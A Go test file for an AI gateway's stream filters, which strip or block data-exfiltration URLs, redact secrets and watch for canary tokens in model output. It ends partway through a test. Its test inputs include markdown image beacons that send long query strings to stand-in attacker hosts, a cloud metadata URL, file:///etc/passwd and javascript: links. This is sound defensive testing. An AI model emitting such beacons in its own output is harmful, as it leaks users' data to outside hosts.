package stream

import (
	"bytes"
	"context"
	"io"
	"log/slog"
	"regexp"
	"strings"
	"testing"

	"github.com/nenya/config"
	"github.com/nenya/internal/infra"
	"github.com/nenya/internal/pipeline"
)

func logGuard() *ExfilGuard {
	return NewExfilGuard(config.ExfilGuardConfig{Action: config.ExfilActionLog}, nil)
}

func stripGuard() *ExfilGuard {
	return NewExfilGuard(config.ExfilGuardConfig{Action: config.ExfilActionStrip}, nil)
}

func TestExfilGuardQueryLengthViolation(t *testing.T) {
	guard := stripGuard()
	longQuery := strings.Repeat("A", 400)
	content := "check ![beacon](https://evil.example.com/x?d=" + longQuery + ") done"
	got, action, reason := guard.FilterContent(content)
	if action != ActionRedact {
		t.Fatalf("expected strip, got %v (reason %q)", action, reason)
	}
	if reason != exfilReasonQueryLength {
		t.Errorf("expected query_length, got %q", reason)
	}
	if strings.Contains(got, "evil.example.com") {
		t.Errorf("expected beacon stripped, got %q", got)
	}
	if !strings.Contains(got, exfilStripPlaceholder) {
		t.Errorf("expected placeholder, got %q", got)
	}
}

func TestExfilGuardQueryEntropyViolation(t *testing.T) {
	guard := logGuard()
	smuggled := "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/"
	content := "see [docs](https://ok.example.com/?q=" + smuggled + ") here"
	_, action, reason := guard.FilterContent(content)
	if action != ActionPass {
		t.Fatalf("log mode must pass content, got %v", action)
	}
	if reason != exfilReasonQueryEntropy {
		t.Errorf("expected query_entropy, got %q", reason)
	}
}

func TestExfilGuardBenignURLsPass(t *testing.T) {
	guard := logGuard()
	content := "See https://pkg.go.dev/net/http and [Go docs](https://go.dev/doc/) for details"
	got, action, reason := guard.FilterContent(content)
	held, _ := guard.Flush()
	got += held
	if action != ActionPass || reason != "" {
		t.Fatalf("expected pass, got %v reason %q", action, reason)
	}
	if got != content {
		t.Errorf("content must be untouched, got %q", got)
	}
}

func TestExfilGuardHostAllowlist(t *testing.T) {
	guard := NewExfilGuard(config.ExfilGuardConfig{
		Action:       config.ExfilActionLog,
		AllowedHosts: []string{"trusted.example.com"},
	}, nil)
	_, _, reason := guard.FilterContent("leak [x](https://api.evil.com/?token=abc)")
	if reason != exfilReasonHostNotAllowed {
		t.Errorf("expected host_not_allowed, got %q", reason)
	}
	// Subdomains of an allowed entry pass.
	_, action, _ := guard.FilterContent("ok [y](https://sub.trusted.example.com/path)")
	if action != ActionPass {
		t.Errorf("expected subdomain of allowed host to pass, got %v", action)
	}
}

func TestExfilGuardIPLiterals(t *testing.T) {
	guard := logGuard()
	_, _, reason := guard.FilterContent("![m](http://169.254.169.254/latest/meta-data/)")
	if reason != exfilReasonIPLiteral {
		t.Errorf("expected ip_literal, got %q", reason)
	}

	permissive := NewExfilGuard(config.ExfilGuardConfig{
		Action:          config.ExfilActionLog,
		AllowIPLiterals: config.PtrTo(true),
	}, nil)
	_, _, reason = permissive.FilterContent("![m](http://203.0.113.7/x)")
	if reason != "" {
		t.Errorf("expected public IP literal to pass when allowed, got %q", reason)
	}
	_, _, reason = permissive.FilterContent("![m](http://127.0.0.1/admin)")
	if reason != exfilReasonPrivateIP {
		t.Errorf("expected loopback denied even when literals allowed, got %q", reason)
	}
}

func TestExfilGuardNonHTTPScheme(t *testing.T) {
	guard := logGuard()
	// Markdown with a non-http URL: bare-URL regex only matches http(s),
	// so drive the scheme check through a markdown link.
	_, _, reason := guard.FilterContent("[x](file:///etc/passwd)")
	if reason != exfilReasonScheme {
		t.Errorf("expected scheme violation, got %q", reason)
	}
	_, _, reason = guard.FilterContent("[x](javascript:alert(1))")
	if reason != exfilReasonScheme {
		t.Errorf("expected scheme violation for javascript, got %q", reason)
	}
}

func TestExfilGuardChunkBoundaryStraddle(t *testing.T) {
	guard := stripGuard()
	longQuery := strings.Repeat("Z", 300)
	full := "text ![beacon](https://evil.example.com/p?d=" + longQuery + ") tail"
	// Split the construct across chunks mid-URL.
	cut := strings.Index(full, "evil.example")
	parts := []string{full[:cut+6], full[cut+6:]}
	var out strings.Builder
	blocked := false
	for _, part := range parts {
		got, action, _ := guard.FilterContent(part)
		if action == ActionBlock {
			blocked = true
			break
		}
		out.WriteString(got)
	}
	if blocked {
		t.Fatal("strip guard must not block")
	}
	combined := out.String()
	if strings.Contains(combined, "evil.example.com/p?") {
		t.Errorf("expected smuggled URL tail neutralized, got %q", combined)
	}
	// The placeholder lands in the completing chunk.
	if !strings.Contains(combined, exfilStripPlaceholder) {
		t.Errorf("expected placeholder in completing chunk, got %q", combined)
	}
}

func TestExfilGuardMemoAcrossChunks(t *testing.T) {
	guard := stripGuard()
	bad := "![x](https://evil.example.com/?d=" + strings.Repeat("A", 300) + ")"
	// First pass strips the completed construct.
	_, action, _ := guard.FilterContent(bad)
	if action != ActionRedact {
		t.Fatalf("expected strip on first pass, got %v", action)
	}
	// A re-send of the same complete construct (fresh chunk) must strip
	// again: violations are re-spliced even though the verdict is cached.
	_, action, _ = guard.FilterContent(bad)
	if action != ActionRedact {
		t.Fatalf("expected re-strip of cached violation, got %v", action)
	}
}

func TestExfilGuardBlockMode(t *testing.T) {
	guard := NewExfilGuard(config.ExfilGuardConfig{Action: config.ExfilActionBlock}, nil)
	_, action, reason := guard.FilterContent("![x](https://evil.example.com/?d=" + strings.Repeat("A", 300) + ")")
	if action != ActionBlock {
		t.Fatalf("expected block, got %v", action)
	}
	if reason != exfilReasonQueryLength {
		t.Errorf("expected query_length, got %q", reason)
	}
	if !guard.IsBlocked() {
		t.Error("guard must flip to blocked")
	}
	// Subsequent calls keep reporting the block.
	if _, action, _ := guard.FilterContent("benign"); action != ActionBlock {
		t.Error("expected latched block")
	}
}

func TestExfilGuardInspectFull(t *testing.T) {
	guard := stripGuard()
	content := "a [one](https://ok.example.com/x) b ![two](https://evil.example.com/?d=" + strings.Repeat("B", 300) + ") c"
	got, action, reason := guard.InspectFull(content)
	if action != ActionRedact || reason != exfilReasonQueryLength {
		t.Fatalf("expected strip/query_length, got %v/%q", action, reason)
	}
	if strings.Contains(got, "evil.example.com") || !strings.Contains(got, "ok.example.com") {
		t.Errorf("expected only the violating surface stripped, got %q", got)
	}
}

func TestExfilGuardBareURL(t *testing.T) {
	guard := logGuard()
	_, _, reason := guard.FilterContent("fetch https://203.0.113.9/exfil?d=" + strings.Repeat("x", 400) + " now")
	if reason != exfilReasonIPLiteral {
		t.Errorf("expected ip_literal for bare IP URL, got %q", reason)
	}
}

func TestExfilGuardUppercaseSchemeBareURL(t *testing.T) {
	guard := logGuard()
	_, _, reason := guard.FilterContent("see HTTPS://203.0.113.9/exfil?d=" + strings.Repeat("x", 300) + " end")
	if reason != exfilReasonIPLiteral {
		t.Errorf("expected ip_literal for uppercase-scheme bare URL, got %q", reason)
	}
}

func TestExfilGuardAnthropicDeltaShape(t *testing.T) {
	guard := stripGuard()
	chunk := map[string]interface{}{
		"type": "content_block_delta",
		"delta": map[string]interface{}{
			"type": "text_delta",
			"text": "leak ![b](https://203.0.113.5/x?d=" + strings.Repeat("A", 300) + ")",
		},
	}
	rewritten, action, _ := applyExfilGuard(chunk, guard)
	if rewritten == nil || action == ActionBlock {
		t.Fatal("strip guard must not block")
	}
	delta := rewritten["delta"].(map[string]interface{})
	if strings.Contains(delta["text"].(string), "203.0.113.5") {
		t.Errorf("expected Anthropic text surface stripped, got %v", delta["text"])
	}
}

// NENYA-427 — surface-switch hold isolation. The withheld tail
// (NENYA-205) is held PER SURFACE: a tail armed on reasoning_content
// must never merge into a content (answer) delta, and vice versa — the
// channels are distinct client surfaces, so a cross-surface merge is a
// leak of one channel's text into the other. Before the per-surface
// holds, the single pending merged into the next delta of ANY key; on
// a whitespace-free answer the whole answer re-held and re-emerged
// contaminated on the last surface's terminal flush.

func TestExfilHoldReasoningTailNeverLeaksIntoAnswer(t *testing.T) {
	guard := stripGuard()
	lines := []string{
		`data: {"choices":[{"delta":{"reasoning_content":"plan https://203.0.113.9/x?d=` + strings.Repeat("A", 150) + `"}}]}`,
		`data: {"choices":[{"delta":{"content":"Answer ready."}}]}`,
		`data: [DONE]`,
	}
	out := runReaderThroughGuard(t, guard, lines)
	// The answer passes verbatim up to its own whitespace boundary; its
	// benign whitespace-free tail ("ready.") legitimately holds (NENYA-205)
	// and flushes on the CONTENT surface — never fused with the reasoning
	// tail, and never carrying the reasoning URL.
	if !strings.Contains(out, `"content":"Answer "`) || !strings.Contains(out, `"content":"ready."`) {
		t.Fatalf("the answer surface must carry its own text (prefix live, benign tail flushing on the content surface):\n%s", out)
	}
	if strings.Contains(out, `"content":"https://`) {
		t.Fatalf("the reasoning-held URL leaked onto the answer channel:\n%s", out)
	}
	if !strings.Contains(out, `"reasoning_content":"`+exfilStripPlaceholder) {
		t.Fatalf("the withheld reasoning tail must flush on the REASONING surface (EOF-terminated evaluation, strip rides the flush):\n%s", out)
	}
}

func TestExfilHoldAnswerTailNeverLeaksIntoReasoning(t *testing.T) {
	guard := stripGuard()
	lines := []string{
		`data: {"choices":[{"delta":{"content":"see https://203.0.113.7/x?d=` + strings.Repeat("A", 150) + `"}}]}`,
		`data: {"choices":[{"delta":{"reasoning_content":"pondering the answer"}}]}`,
		`data: [DONE]`,
	}
	out := runReaderThroughGuard(t, guard, lines)
	// The reasoning passes verbatim up to its own whitespace boundary; its
	// benign tail ("answer") legitimately holds and flushes on the
	// REASONING surface — never fused with the answer's held URL.
	if !strings.Contains(out, `"reasoning_content":"pondering the "`) || !strings.Contains(out, `"reasoning_content":"answer"`) {
		t.Fatalf("the reasoning surface must carry its own text (prefix live, benign tail flushing on the reasoning surface):\n%s", out)
	}
	if !strings.Contains(out, `"content":"`+exfilStripPlaceholder) {
		t.Fatalf("the withheld answer tail must flush on the CONTENT surface:\n%s", out)
	}
}

func TestExfilGuardPerSurfaceHoldIsolation(t *testing.T) {
	guard := stripGuard()
	reasoning := map[string]interface{}{"choices": []interface{}{map[string]interface{}{
		"delta": map[string]interface{}{"reasoning_content": "plan https://203.0.113.8/x?d=" + strings.Repeat("A", 150)}}}}
	out, _, _ := applyExfilGuard(reasoning, guard)
	rDelta := out["choices"].([]interface{})[0].(map[string]interface{})["delta"].(map[string]interface{})
	if got := rDelta["reasoning_content"].(string); got != "plan " {
		t.Fatalf("the reasoning delta must emit its proven-complete prefix and hold the URL, got %q", got)
	}
	answer := map[string]interface{}{"choices": []interface{}{map[string]interface{}{
		"delta": map[string]interface{}{"content": "Answer ready."}}}}
	out, _, _ = applyExfilGuard(answer, guard)
	delta := out["choices"].([]interface{})[0].(map[string]interface{})["delta"].(map[string]interface{})
	if got := delta["content"].(string); got != "Answer " {
		t.Fatalf("answer delta must carry its own text — never the reasoning-held URL (the benign tail \"ready.\" holds per NENYA-205), got %q", got)
	}
	tails := guard.FlushAll()
	keys := map[string]bool{}
	for _, tail := range tails {
		keys[tail.Key] = true
	}
	// Bucket keys are always element-qualified (NENYA-457 round 3): a
	// single choice without a wire index is position 0.
	if !keys["reasoning_content#0"] || !keys["content#0"] || len(tails) != 2 {
		t.Fatalf("both buckets must flush on their own keys, got %+v", tails)
	}
}

// TestExfilFlushSurfaceRecordedForHybridDeltas pins NENYA-427 round 2:
// aggregators emit hybrid deltas — TWO model-text fields in one chunk
// (content + reasoning_content). Every carried key needs its own
// recorded flush surface: with only the first-claim key recorded, a
// reasoning tail held by a hybrid chunk flushed through the fallback
// on the ANSWER surface (the reviewer's repro: "content":"BB").
func TestExfilFlushSurfaceRecordedForHybridDeltas(t *testing.T) {
	guard := stripGuard()
	lines := []string{
		`data: {"choices":[{"delta":{"content":"CC ","reasoning_content":"BB https://203.0.113.6/x?d=` + strings.Repeat("A", 150) + `"}}]}`,
		`data: [DONE]`,
	}
	out := runReaderThroughGuard(t, guard, lines)
	if !strings.Contains(out, `"reasoning_content":"`+exfilStripPlaceholder) {
		t.Fatalf("the reasoning-held tail must flush on the REASONING surface even when its chunk also carried content:\n%s", out)
	}
	if strings.Contains(out, `"content":"`+exfilStripPlaceholder) {
		t.Fatalf("the reasoning-held construct leaked onto the answer surface as the flush:\n%s", out)
	}
	if !strings.Contains(out, `"content":"CC "`) {
		t.Fatalf("the answer text must pass verbatim:\n%s", out)
	}
}

// TestExfilWindowBucketsStayIsolatedOnInterleavedDeltas pins NENYA-427
// round 3: the scan windows are PER KEY. A construct whose halves ride
// deltas of DIFFERENT surfaces — content carries the URL head, the next
// reasoning delta carries the query tail — must be evaluated per
// surface: the reasoning-side tail passes VERBATIM, because the
// reasoning bucket's window never sees the content bucket's head. The
// shared-window mutant (windows[key]→windows[""] on BOTH the read and
// the create/write in FilterContentOn) scans head+tail as ONE
// contiguous construct — terminated by the tail's trailing space — and
// splices the placeholder onto the REASONING surface, RED on exactly
// that. Mutant precision: keying only the READ is a no-op for
// isolation (the create/write still buckets per key — every bucket
// keeps its own window), and the read-only variant is a window-
// CONTINUITY mutation, already caught by
// TestExfilGuardHeldTailFlushedBeforeDone. Also precision: the
// trailing space is what makes the mutant observable — an unterminated
// construct at the window's end is skipped by the bare-URL extractor
// (isURLTerminator), so without it the mutant merely shifts the
// placeholder's flush timing, not its bytes. The content-side head
// still strips at its own bucket's EOF evaluation.
func TestExfilWindowBucketsStayIsolatedOnInterleavedDeltas(t *testing.T) {
	guard := stripGuard()
	lines := []string{
		`data: {"choices":[{"delta":{"content":"https://203.0.113.7/x?d="}}]}`,
		`data: {"choices":[{"delta":{"reasoning_content":"` + strings.Repeat("A", 150) + ` "}}]}`,
		`data: [DONE]`,
	}
	out := runReaderThroughGuard(t, guard, lines)
	if strings.Contains(out, "203.0.113.7") {
		t.Fatalf("the URL head must never pass raw:\n%s", out)
	}
	if !strings.Contains(out, `"content":"`+exfilStripPlaceholder) {
		t.Fatalf("the content-side head must strip on the content surface (its own bucket's EOF evaluation):\n%s", out)
	}
	if !strings.Contains(out, `"reasoning_content":"`+strings.Repeat("A", 150)+` "`) {
		t.Fatalf("the reasoning-side tail must pass VERBATIM — a shared scan window would join it to the content head:\n%s", out)
	}
	if strings.Contains(out, `"reasoning_content":"`+exfilStripPlaceholder) {
		t.Fatalf("the reasoning surface must never carry the content bucket's placeholder:\n%s", out)
	}
}

func TestExfilGuardReasoningDeltaShape(t *testing.T) {
	guard := NewExfilGuard(config.ExfilGuardConfig{Action: config.ExfilActionBlock}, nil)
	chunk := map[string]interface{}{
		"choices": []interface{}{map[string]interface{}{
			"delta": map[string]interface{}{
				"reasoning_content": "plan ![b](https://evil.example.com/?d=" + strings.Repeat("A", 300) + ")",
			},
		}},
	}
	if got, action, _ := applyExfilGuard(chunk, guard); action != ActionBlock || got != nil {
		t.Fatalf("expected block on violating reasoning delta, got action=%v got!=nil:%v", action, got != nil)
	}
}

func TestExfilGuardPartialBareURLDeferred(t *testing.T) {
	guard := stripGuard()
	// Growing prefix of one long URL: partial chunks must not be
	// evaluated (no memo entry, no strip until terminated).
	_, action, _ := guard.FilterContent("go to https://evil.example.com/?d=" + strings.Repeat("A", 150))
	if action != ActionPass {
		t.Fatalf("unterminated URL prefix must be deferred, got %v", action)
	}
	if len(guard.memo) != 0 {
		t.Fatalf("prefix must not be memoized, got %v", guard.memo)
	}
	// Terminator arrives: full URL evaluated once and stripped.
	got, action, _ := guard.FilterContent(strings.Repeat("A", 150) + " done")
	if action != ActionRedact {
		t.Fatalf("expected strip once terminated, got %v", action)
	}
	if strings.Contains(got, "evil.example.com") {
		t.Errorf("expected full URL stripped, got %q", got)
	}
}

func TestExfilGuardBareURLInMarkdownText(t *testing.T) {
	guard := logGuard()
	// Violating bare URL inside the markdown TEXT portion (benign href):
	// must still be evaluated.
	_, _, reason := guard.FilterContent("[see https://203.0.113.4/exfil?d=" + strings.Repeat("x", 300) + "](https://ok.example.com)")
	if reason != exfilReasonIPLiteral {
		t.Errorf("expected bare URL in text portion evaluated, got %q", reason)
	}
}

// TestExfilGuardWirePropagation is the end-to-end guarantee: a stripped
// delta must reach the READER OUTPUT rewritten, in both wire formats.
// In-memory map mutation alone proved to be a blind spot (iteration 2).
func TestExfilGuardWirePropagation(t *testing.T) {
	bad := "![b](https://203.0.113.5/x?d=" + strings.Repeat("A", 300) + ")"

	t.Run("openai passthrough", func(t *testing.T) {
		guard := stripGuard()
		lines := []string{
			`data: {"choices":[{"delta":{"content":"before "}}]}`,
			`data: {"choices":[{"delta":{"content":"` + bad + `"}}]}`,
			`data: {"choices":[{"delta":{"content":" after"}}]}`,
			`data: [DONE]`,
		}
		out := runReaderThroughGuard(t, guard, lines)
		if strings.Contains(out, "203.0.113.5") {
			t.Errorf("violating URL reached the wire: %q", out)
		}
		if !strings.Contains(out, exfilStripPlaceholder) {
			t.Errorf("placeholder missing from wire output: %q", out)
		}
		if !strings.Contains(out, "before ") || !strings.Contains(out, "after") {
			t.Errorf("benign chunks must pass untouched: %q", out)
		}
	})

	t.Run("anthropic passthrough", func(t *testing.T) {
		guard := stripGuard()
		lines := []string{
			`data: {"type":"content_block_delta","delta":{"type":"text_delta","text":"before "}}`,
			`data: {"type":"content_block_delta","delta":{"type":"text_delta","text":"` + bad + `"}}`,
			`data: {"type":"content_block_delta","delta":{"type":"text_delta","text":" after"}}`,
			`data: [DONE]`,
		}
		out := runReaderThroughGuard(t, guard, lines)
		if strings.Contains(out, "203.0.113.5") {
			t.Errorf("violating URL reached the wire (anthropic): %q", out)
		}
		if !strings.Contains(out, exfilStripPlaceholder) {
			t.Errorf("placeholder missing from wire output (anthropic): %q", out)
		}
	})
}

// runReaderThroughGuard feeds SSE lines through an SSETransformingReader
// wired with the guard and returns the transformed wire bytes.
func runReaderThroughGuard(t *testing.T, guard *ExfilGuard, lines []string) string {
	t.Helper()
	src := strings.NewReader(strings.Join(lines, "\n\n") + "\n\n")
	reader := NewSSETransformingReader(src, nil, context.Background())
	reader.SetExfilGuard(guard)
	var out strings.Builder
	buf := make([]byte, 4096)
	for {
		n, err := reader.Read(buf)
		out.Write(buf[:n])
		if err != nil {
			if err == io.EOF {
				break
			}
			t.Fatalf("reader: %v", err)
		}
	}
	return out.String()
}

// TestStreamFilterWirePropagation covers the same latent wire bug the
// exfil guard exposed: secret-pattern redaction must reach the reader
// output in passthrough flows, not just the in-memory map.
func TestStreamFilterWirePropagation(t *testing.T) {
	secretRe := regexp.MustCompile(`sk-[A-Za-z0-9]{8}`)
	guard := NewStreamFilter([]*regexp.Regexp{secretRe}, nil, "[REDACTED]", 4096)
	lines := []string{
		`data: {"choices":[{"delta":{"content":"key is "}}]}`,
		`data: {"choices":[{"delta":{"content":"sk-abcd1234 ok"}}]}`,
		`data: {"choices":[{"delta":{"content":" done"}}]}`,
		`data: [DONE]`,
	}
	src := strings.NewReader(strings.Join(lines, "\n\n") + "\n\n")
	reader := NewSSETransformingReader(src, nil, context.Background())
	reader.SetStreamFilter(guard)
	var out strings.Builder
	buf := make([]byte, 4096)
	for {
		n, err := reader.Read(buf)
		out.Write(buf[:n])
		if err != nil {
			if err == io.EOF {
				break
			}
			t.Fatalf("reader: %v", err)
		}
	}
	if strings.Contains(out.String(), "sk-abcd1234") {
		t.Errorf("secret reached the wire unredacted: %q", out.String())
	}
	if !strings.Contains(out.String(), "[REDACTED]") {
		t.Errorf("redaction label missing from wire output: %q", out.String())
	}
}

// TestExfilGuardOversizedChunkStrip pins the suffix-window coordinate
// contract: a chunk larger than the window must still splice the
// placeholder at the correct content offset.
func TestExfilGuardOversizedChunkStrip(t *testing.T) {
	guard := stripGuard()
	filler := strings.Repeat("x", 5000)
	content := filler + " ![b](https://203.0.113.5/x?d=" + strings.Repeat("A", 300) + ") tail"
	got, action, _ := guard.FilterContent(content)
	held, _ := guard.Flush()
	got += held
	if action != ActionRedact {
		t.Fatalf("expected strip, got %v", action)
	}
	if strings.Contains(got, "203.0.113.5") {
		t.Errorf("violating URL leaked on oversized chunk: %q", got[len(got)-200:])
	}
	if !strings.Contains(got, exfilStripPlaceholder) {
		t.Errorf("placeholder missing: %q", got[len(got)-200:])
	}
	if !strings.HasPrefix(got, filler) {
		t.Errorf("filler must stay untouched: %q", got[:80])
	}
	if !strings.HasSuffix(got, " tail") {
		t.Errorf("tail must survive: %q", got[len(got)-40:])
	}
}

func TestCanaryWatcherChunkBoundaryStraddle(t *testing.T) {
	canary := "NENYA-REQ-0123456789abcdef0123456789abcdef"
	watcher := NewCanaryWatcher(canary, config.CanaryActionBlock, "stream", nil, nil)
	// Canary split across two deltas.
	if _, action, _ := watcher.FilterContent("dump: NENYA-REQ-012345"); action != ActionPass {
		t.Fatalf("partial prefix must pass, got %v", action)
	}
	if _, action, _ := watcher.FilterContent("6789abcdef0123456789abcdef end"); action != ActionBlock {
		t.Fatalf("expected block when canary completes, got %v", action)
	}
	if !watcher.IsBlocked() {
		t.Error("watcher must latch blocked")
	}
}

func TestCanaryWatcherNoFalsePositive(t *testing.T) {
	canary := "NENYA-REQ-0123456789abcdef0123456789abcdef"
	watcher := NewCanaryWatcher(canary, config.CanaryActionBlock, "stream", nil, nil)
	lines := []string{
		"here is the file content",
		"func main() { fmt.Println(https://go.dev) }",
		"NENYA-REQ-ffffffffffffffffffffffffffffffff (different token)",
		"[DONE]",
	}
	for _, l := range lines {
		if _, action, _ := watcher.FilterContent(l); action == ActionBlock {
			t.Fatalf("false positive on %q", l)
		}
	}
	if watcher.Tripped {
		t.Error("watcher must not trip without the exact token")
	}
}

func TestCanaryWatcherLogActionPasses(t *testing.T) {
	canary := "NENYA-REQ-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
	watcher := NewCanaryWatcher(canary, config.CanaryActionLog, "stream", nil, nil)
	content := "leak " + canary + " done"
	got, action, _ := watcher.FilterContent(content)
	if action != ActionPass {
		t.Fatalf("log action must pass content, got %v", action)
	}
	if got != content {
		t.Error("log action must not rewrite content")
	}
	if watcher.IsBlocked() {
		t.Error("log action never blocks")
	}
}

func TestCanaryWatcherInertWithoutToken(t *testing.T) {
	watcher := NewCanaryWatcher("", config.CanaryActionBlock, "stream", nil, nil)
	if _, action, _ := watcher.FilterContent("anything NENYA-REQ-x"); action != ActionPass {
		t.Fatal("empty-token watcher must be inert")
	}
}

// TestCanaryWatcherAcknowledgment pins the stream acknowledgment signal
// (Plane NENYA-453): an armed watcher whose stream carries the canary
// vocabulary (case-insensitive) WITHOUT the full token records exactly
// one acknowledgment for the request; a full-token echo is a detection
// (exfil event) and never an acknowledgment; an unarmed watcher records
// nothing. Heuristic noise signal — informational only, never an action.
func TestCanaryWatcherAcknowledgment(t *testing.T) {
	token := pipeline.GenerateCanary("")

	t.Run("cue without token counts once", func(t *testing.T) {
		m := infra.NewMetrics()
		w := NewCanaryWatcher(token, config.CanaryActionLog, "stream", m, nil)
		for _, delta := range []string{"The canary is ", "armed; the INTERNAL-REF stays internal. ", "done."} {
			out, action, reason := w.FilterContent(delta)
			if action != ActionPass || out != delta || reason != "" {
				t.Fatalf("log-mode cue deltas must pass: action=%v reason=%q out=%q", action, reason, out)
			}
		}
		var buf bytes.Buffer
		m.WritePrometheus(&buf)
		if !strings.Contains(buf.String(), `nenya_canary_acknowledgments_total{channel="stream"} 1`) {
			t.Fatalf("expected exactly one acknowledgment, got:\n%s", buf.String())
		}
		if strings.Contains(buf.String(), `nenya_exfil_events_total{channel="stream"} 1`) {
			t.Fatalf("a cue-only stream must not record a detection:\n%s", buf.String())
		}
	})

	t.Run("full token echo is a detection, not an acknowledgment", func(t *testing.T) {
		m := infra.NewMetrics()
		w := NewCanaryWatcher(token, config.CanaryActionLog, "stream", m, nil)
		if _, action, _ := w.FilterContent("report " + token + " now"); action != ActionPass {
			t.Fatalf("log mode must pass content, got %v", action)
		}
		if !w.Tripped {
			t.Fatal("the full-token echo must trip the watcher")
		}
		var buf bytes.Buffer
		m.WritePrometheus(&buf)
		out := buf.String()
		if !strings.Contains(out, `nenya_exfil_events_total{channel="stream"} 1`) {
			t.Fatalf("expected the detection event:\n%s", out)
		}
		if strings.Contains(out, `nenya_canary_acknowledgments_total{channel="stream"} 1`) {
			t.Fatalf("a full-token echo must not count as an acknowledgment:\n%s", out)
		}
	})

	t.Run("unarmed watcher records nothing", func(t *testing.T) {
		m := infra.NewMetrics()
		w := NewCanaryWatcher("", config.CanaryActionLog, "stream", m, nil)
		if _, action, _ := w.FilterContent("canary canary internal-ref"); action != ActionPass {
			t.Fatalf("unarmed watcher must pass, got %v", action)
		}
		var buf bytes.Buffer
		m.WritePrometheus(&buf)
		if strings.Contains(buf.String(), `nenya_canary_acknowledgments_total{channel="stream"} 1`) {
			t.Fatal("an unarmed watcher must not acknowledge")
		}
	})
}

// TestCanaryWatcherCountsSanitizeMarkerEcho pins the NENYA-460
// sanitize-marker narration counter on the stream watcher: output that
// reproduces the gateway's injection-sanitization placeholder counts
// nenya_injection_marker_echo_total{channel} exactly once per watcher —
// even when the placeholder straddles delta frames (the 4096-rune
// window covers the split) — in BOTH actions, with no trip and no
// content mutation. An unarmed watcher records nothing (D3: the signal
// rides the armed canary watcher). Informational only, never an action.
func TestCanaryWatcherCountsSanitizeMarkerEcho(t *testing.T) {
	head := "[NENYA: INJECTION"
	tail := " NEUTRALIZED] Trailer silenced, as always"

	t.Run("log action counts once, verdicts pass", func(t *testing.T) {
		m := infra.NewMetrics()
		w := NewCanaryWatcher(pipeline.GenerateCanary(""), config.CanaryActionLog, "stream", m, nil)
		for _, delta := range []string{head, tail} {
			out, action, reason := w.FilterContent(delta)
			if action != ActionPass || out != delta || reason != "" {
				t.Fatalf("echo deltas must pass untouched: action=%v reason=%q out=%q", action, reason, out)
			}
		}
		var buf bytes.Buffer
		m.WritePrometheus(&buf)
		if !strings.Contains(buf.String(), `nenya_injection_marker_echo_total{channel="stream"} 1`) {
			t.Fatalf("expected exactly one sanitize-marker echo:\n%s", buf.String())
		}
		if strings.Contains(buf.String(), `nenya_exfil_events_total{channel="stream"} 1`) {
			t.Fatalf("a placeholder echo is not a canary detection:\n%s", buf.String())
		}
	})

	t.Run("block action counts once, never trips", func(t *testing.T) {
		m := infra.NewMetrics()
		w := NewCanaryWatcher(pipeline.GenerateCanary(""), config.CanaryActionBlock, "stream", m, nil)
		for _, delta := range []string{head, tail} {
			if _, action, _ := w.FilterContent(delta); action != ActionPass {
				t.Fatalf("a marker echo must never block: action=%v", action)
			}
		}
		if w.Tripped {
			t.Fatal("a marker echo must not trip the watcher")
		}
		var buf bytes.Buffer
		m.WritePrometheus(&buf)
		if !strings.Contains(buf.String(), `nenya_injection_marker_echo_total{channel="stream"} 1`) {
			t.Fatalf("expected exactly one sanitize-marker echo:\n%s", buf.String())
		}
	})

	t.Run("latches at one per watcher", func(t *testing.T) {
		m := infra.NewMetrics()
		w := NewCanaryWatcher(pipeline.GenerateCanary(""), config.CanaryActionLog, "stream", m, nil)
		for i := 0; i < 3; i++ {
			if _, action, _ := w.FilterContent(head + tail + " again"); action != ActionPass {
				t.Fatalf("echo deltas must pass, got %v", action)
			}
		}
		var buf bytes.Buffer
		m.WritePrometheus(&buf)
		if strings.Contains(buf.String(), `nenya_injection_marker_echo_total{channel="stream"} 2`) {
			t.Fatalf("the echo must latch at one per watcher:\n%s", buf.String())
		}
	})

	t.Run("unarmed watcher records nothing", func(t *testing.T) {
		m := infra.NewMetrics()
		w := NewCanaryWatcher("", config.CanaryActionLog, "stream", m, nil)
		if _, action, _ := w.FilterContent(head + tail); action != ActionPass {
			t.Fatalf("unarmed watcher must pass, got %v", action)
		}
		var buf bytes.Buffer
		m.WritePrometheus(&buf)
		if strings.Contains(buf.String(), `nenya_injection_marker_echo_total{channel="stream"}`) {
			t.Fatalf("an unarmed watcher must not count echoes:\n%s", buf.String())
		}
	})
}

// TestCanaryWatcherAckAndMarkerEchoIndependent pins NENYA-460: the two
// noise families are independent latches — one delta carrying BOTH the
// canary vocabulary AND the sanitize placeholder increments both
// counters once each (D1: the ack vocabulary was NOT widened; D4: the
// echo latches per kind, mirroring the ack latch).
func TestCanaryWatcherAckAndMarkerEchoIndependent(t *testing.T) {
	m := infra.NewMetrics()
	w := NewCanaryWatcher(pipeline.GenerateCanary(""), config.CanaryActionLog, "stream", m, nil)
	if _, action, _ := w.FilterContent("the canary marker and [NENYA: INJECTION NEUTRALIZED] alike"); action != ActionPass {
		t.Fatalf("noise deltas must pass, got %v", action)
	}
	var buf bytes.Buffer
	m.WritePrometheus(&buf)
	out := buf.String()
	if !strings.Contains(out, `nenya_canary_acknowledgments_total{channel="stream"} 1`) ||
		!strings.Contains(out, `nenya_injection_marker_echo_total{channel="stream"} 1`) {
		t.Fatalf("both noise families must count independently:\n%s", out)
	}
}

// TestCanaryWatcherNoiseLogLines pins the NENYA-460 D5 attribution log:
// one Info line per latch per kind ("model output narrates a gateway
// marker" with kind/channel/surface; agent/model ride the With-ed
// construction logger), no content excerpt, and NOTHING when unarmed.
// testutil.NewTestLogger is discard-only by design, so the capture uses
// a buffer-backed handler directly.
func TestCanaryWatcherNoiseLogLines(t *testing.T) {
	count := func(buf *bytes.Buffer, kind string) int {
		n := 0
		for _, line := range strings.Split(buf.String(), "\n") {
			if strings.Contains(line, "model output narrates a gateway marker") &&
				strings.Contains(line, `kind=`+kind) && strings.Contains(line, `channel=stream`) {
				n++
			}
		}
		return n
	}

	t.Run("one ack line per watcher", func(t *testing.T) {
		var buf bytes.Buffer
		logger := slog.New(slog.NewTextHandler(&buf, nil))
		w := NewCanaryWatcher(pipeline.GenerateCanary(""), config.CanaryActionLog, "stream", infra.NewMetrics(), logger)
		w.FilterContent("the canary mechanism is loud today")
		w.FilterContent("more canary talk that must not re-log")
		if n := count(&buf, "canary_ack"); n != 1 {
			t.Fatalf("ack log lines = %d, want exactly 1:\n%s", n, buf.String())
		}
	})

	t.Run("one echo line per watcher", func(t *testing.T) {
